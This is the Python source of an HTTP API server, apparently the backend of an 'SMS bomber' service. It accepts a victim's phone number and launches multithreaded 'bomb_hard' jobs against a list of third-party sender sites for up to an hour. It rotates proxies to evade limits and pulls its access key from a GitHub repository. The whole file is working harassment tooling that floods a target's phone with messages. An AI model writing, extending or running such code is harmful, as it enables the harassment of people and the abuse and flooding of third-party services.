from __future__ import annotations

import argparse
import base64
import hmac
import json
import os
import re
import secrets
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import urlparse

import requests

from bomber import BombConfig, PROXY_FILE, SENDERS, bomb_hard, load_proxy_file

JOBS: dict[str, dict] = {}
JOBS_LOCK = threading.Lock()
API_KEY = ""
API_REPO = ""
GH_TOKEN = ""
REGION = ""
KEY_CACHE: dict[str, object] = {"time": 0.0, "value": ""}


def current_key() -> str:
    if API_REPO and GH_TOKEN:
        now = time.time()
        if float(KEY_CACHE["time"] or 0.0) > 0 and now - float(KEY_CACHE["time"]) < 10:
            return str(KEY_CACHE["value"] or "")
        try:
            response = requests.get(
                f"https://api.github.com/repos/{API_REPO}/contents/api_key.txt",
                headers={
                    "Accept": "application/vnd.github+json",
                    "Authorization": f"Bearer {GH_TOKEN}",
                    "X-GitHub-Api-Version": "2022-11-28",
                },
                params={"ref": "main"},
                timeout=5,
            )
            if response.status_code == 200:
                encoded = str(response.json().get("content") or "")
                value = base64.b64decode(encoded).decode("utf-8", "replace").strip() if encoded else ""
                if value and value != "FILL":
                    KEY_CACHE["time"] = now
                    KEY_CACHE["value"] = value
                    return value
        except (requests.RequestException, ValueError):
            pass
    return API_KEY


def record(job_id: str, result) -> None:
    with JOBS_LOCK:
        job = JOBS.get(job_id)
        if job is None:
            return
        job["total"] += 1
        if result[1]:
            job["ok"] += 1
        else:
            job["fail"] += 1


def run_job(job_id: str, cfg: BombConfig, stop: threading.Event) -> None:
    try:
        bomb_hard(cfg, stop=stop, callback=lambda result: record(job_id, result))
        with JOBS_LOCK:
            job = JOBS.get(job_id)
            if job is not None:
                job["status"] = "stopped" if stop.is_set() else "done"
                job["finished"] = time.time()
    except Exception as exc:
        with JOBS_LOCK:
            job = JOBS.get(job_id)
            if job is not None:
                job["status"] = "error"
                job["error"] = str(exc)
                job["finished"] = time.time()


def snapshot(job: dict) -> dict:
    return {
        "id": job["id"],
        "status": job["status"],
        "seconds": job["seconds"],
        "threads": job["threads"],
        "sites": job["sites"],
        "remaining": max(0, int(job["deadline"] - time.time())),
        "ok": job["ok"],
        "fail": job["fail"],
        "total": job["total"],
        "error": job.get("error", ""),
    }


def parse_int(value, default: int, name: str, low: int, high: int) -> int:
    if value is None or value == "":
        value = default
    try:
        number = int(value)
    except (TypeError, ValueError):
        raise ValueError(f"{name} must be an integer")
    if not low <= number <= high:
        raise ValueError(f"{name} must be between {low} and {high}")
    return number


def parse_sites(value) -> list[str]:
    if isinstance(value, str):
        sites = [part.strip() for part in value.split(",") if part.strip()]
    elif isinstance(value, list):
        sites = [str(part).strip() for part in value if str(part).strip()]
    else:
        sites = []
    if not sites:
        return list(SENDERS)
    invalid = [site for site in sites if site not in SENDERS]
    if invalid:
        raise ValueError(f"unknown sites: {', '.join(invalid)}")
    return sites


class Handler(BaseHTTPRequestHandler):
    server_version = "SionAPI/1.0"

    def send_json(self, status: int, payload: dict) -> None:
        body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def authorized(self, payload: dict | None = None) -> bool:
        header = self.headers.get("Authorization", "")
        token = header[7:].strip() if header.lower().startswith("bearer ") else ""
        if not token:
            token = self.headers.get("X-API-Key", "").strip()
        if not token and isinstance(payload, dict):
            token = str(payload.get("key", "")).strip()
        active = current_key()
        return bool(active) and hmac.compare_digest(token, active)

    def do_GET(self) -> None:
        path = urlparse(self.path).path
        if path == "/health":
            with JOBS_LOCK:
                active = sum(1 for job in JOBS.values() if job["status"] == "running")
            self.send_json(200, {"ok": True, "active": active, "region": REGION})
            return
        if path.startswith("/jobs/"):
            if not self.authorized():
                self.send_json(401, {"error": "unauthorized"})
                return
            job_id = path.rsplit("/", 1)[-1]
            with JOBS_LOCK:
                job = JOBS.get(job_id)
                data = snapshot(job) if job else None
            if data is None:
                self.send_json(404, {"error": "job not found"})
            else:
                self.send_json(200, data)
            return
        self.send_json(404, {"error": "not found"})

    def do_POST(self) -> None:
        path = urlparse(self.path).path
        if path not in ("/bomb", "/stop"):
            self.send_json(404, {"error": "not found"})
            return
        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = 0
        if length <= 0 or length > 1_000_000:
            self.send_json(400, {"error": "invalid body"})
            return
        try:
            payload = json.loads(self.rfile.read(length))
        except (ValueError, UnicodeDecodeError):
            self.send_json(400, {"error": "invalid json"})
            return
        if not isinstance(payload, dict):
            self.send_json(400, {"error": "invalid json"})
            return
        if not self.authorized(payload):
            self.send_json(401, {"error": "unauthorized"})
            return
        if path == "/stop":
            job_id = str(payload.get("id") or payload.get("job_id") or "").strip()
            stop_all = payload.get("all") is True or job_id.lower() == "all"
            with JOBS_LOCK:
                if stop_all:
                    targets = [job for job in JOBS.values() if job["status"] == "running"]
                else:
                    if not job_id:
                        self.send_json(400, {"error": "id required"})
                        return
                    job = JOBS.get(job_id)
                    if job is None:
                        self.send_json(404, {"error": "job not found"})
                        return
                    if job["status"] != "running":
                        self.send_json(409, {"error": "job not running"})
                        return
                    targets = [job]
                stopping = []
                for job in targets:
                    job["stop"].set()
                    stopping.append(job["id"])
            self.send_json(200, {"stopping": stopping})
            return
        try:
            phone = re.sub(r"\D", "", str(payload.get("phone", "")))
            if len(phone) not in (10, 11):
                raise ValueError("phone must be 10 or 11 digits")
            seconds = parse_int(payload.get("seconds"), 30, "seconds", 1, 3600)
            threads = parse_int(payload.get("threads"), 32, "threads", 1, 512)
            sites = parse_sites(payload.get("sites", ""))
            proxy = str(payload.get("proxy") or "").strip()
        except ValueError as exc:
            self.send_json(400, {"error": str(exc)})
            return

        proxies = []
        if PROXY_FILE.exists():
            try:
                proxies = load_proxy_file(PROXY_FILE)
            except (OSError, ValueError):
                proxies = []
        if proxy:
            selected = [
                item for item in proxies
                if f"{item.host}:{item.port}" == proxy
            ]
            if not selected:
                self.send_json(400, {"error": "selected proxy not found"})
                return
            proxies = selected
        cfg = BombConfig(
            phone=phone,
            sites=sites,
            seconds=seconds,
            threads=threads,
            use_proxy=bool(proxies),
            proxies=proxies,
        )
        job_id = secrets.token_hex(4)
        stop = threading.Event()
        with JOBS_LOCK:
            JOBS[job_id] = {
                "id": job_id,
                "status": "running",
                "seconds": seconds,
                "threads": threads,
                "sites": sites,
                "deadline": time.time() + seconds,
                "ok": 0,
                "fail": 0,
                "total": 0,
                "stop": stop,
            }
        threading.Thread(target=run_job, args=(job_id, cfg, stop), daemon=True).start()
        self.send_json(202, {"id": job_id, "status": "running"})

    def log_message(self, format: str, *args) -> None:
        return


def main() -> None:
    global API_KEY, API_REPO, GH_TOKEN, REGION
    parser = argparse.ArgumentParser(description="SION direct SMS API server")
    parser.add_argument("--host", default=os.environ.get("SION_API_HOST", "0.0.0.0"))
    parser.add_argument("--port", type=int, default=int(os.environ.get("PORT") or os.environ.get("SION_API_PORT") or "8080"))
    parser.add_argument("--key", default=os.environ.get("SION_API_KEY", ""))
    parser.add_argument("--key-file", default=os.environ.get("SION_API_KEY_FILE", ""))
    args = parser.parse_args()

    key = args.key.strip()
    if not key:
        path = Path(args.key_file) if args.key_file else Path(__file__).with_name("api_key.txt")
        if path.exists():
            key = path.read_text(encoding="utf-8").strip()
    API_REPO = str(os.environ.get("SION_API_REPO") or "").strip()
    GH_TOKEN = str(os.environ.get("GH_TOKEN") or "").strip()
    REGION = str(os.environ.get("SION_API_REGION") or "").strip()
    if not key or key == "FILL":
        raise SystemExit("SION_API_KEY or api_key.txt is required")
    API_KEY = key

    server = ThreadingHTTPServer((args.host, args.port), Handler)
    print(f"api server on http://{args.host}:{args.port}", flush=True)
    server.serve_forever()


if __name__ == "__main__":
    main()
